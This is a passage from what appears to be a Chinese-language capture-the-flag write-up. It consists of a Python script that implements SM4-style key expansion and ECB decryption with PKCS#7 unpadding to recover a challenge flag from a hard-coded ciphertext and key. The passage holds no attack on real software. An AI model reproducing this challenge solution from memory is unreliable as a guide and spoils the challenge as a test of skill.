    return l_transform(tau(x))

def tp(x: int) -> int:
    return lp_transform(tau(x))

def u32_be_list(buf: bytes) -> list[int]:
    return [int.from_bytes(buf[i:i + 4], "big") for i in range(0, len(buf), 4)]

def expand_key(key: bytes) -> list[int]:
    if len(key) != BLOCK_SIZE:
        raise ValueError("key 必须是 16 字节")
    mk = u32_be_list(key)
    k = [mk[i] ^ FK[i] for i in range(4)]
    rk: list[int] = []
    for i in range(ROUNDS):
        nxt = k[i] ^ tp(k[i + 1] ^ k[i + 2] ^ k[i + 3] ^ CK[i])
        k.append(nxt & MASK32)
        rk.append(k[-1])
    return rk

def encrypt_block(block: bytes, round_keys: list[int]) -> bytes:
    if len(block) != BLOCK_SIZE:
        raise ValueError("block 必须是 16 字节")
    x = u32_be_list(block)
    for rk in round_keys:
        x.append((x[-4] ^ t(x[-3] ^ x[-2] ^ x[-1] ^ rk)) & MASK32)
    return b"".join(word.to_bytes(4, "big") for word in reversed(x[-4:]))

def decrypt_block(block: bytes, round_keys: list[int]) -> bytes:
    return encrypt_block(block, list(reversed(round_keys)))

def pkcs7_unpad(data: bytes, block_size: int = BLOCK_SIZE) -> bytes:
    if not data or len(data) % block_size:
        raise ValueError("填充数据长度不合法")
    pad_len = data[-1]
    if pad_len == 0 or pad_len > block_size:
        raise ValueError("PKCS#7 padding 非法")
    if data[-pad_len:] != bytes([pad_len]) * pad_len:
        raise ValueError("PKCS#7 padding 非法")
    return data[:-pad_len]

def decrypt_ecb(ciphertext: bytes, key: bytes) -> bytes:
    if len(ciphertext) % BLOCK_SIZE:
        raise ValueError("密文长度必须是 16 的倍数")
    round_keys = expand_key(key)
    out = bytearray()
    for i in range(0, len(ciphertext), BLOCK_SIZE):
        out.extend(decrypt_block(ciphertext[i:i + BLOCK_SIZE], round_keys))
    return pkcs7_unpad(bytes(out))

def main() -> None:
    ciphertext = bytes.fromhex(FLAG_CT_HEX)
    plaintext = decrypt_ecb(ciphertext, KEY)

    print("plaintext hex:")
    print(plaintext.hex())

    print("\nplaintext text:")
    try:
        text = plaintext.decode("utf-8")
    except UnicodeDecodeError:
        text = plaintext.decode("utf-8", errors="replace")
    print(text)

if __name__ == "__main__":
    main()
```

![img](https://cdn.jsdelivr.net/gh/seeker-fang/Images//202603151132954.png)
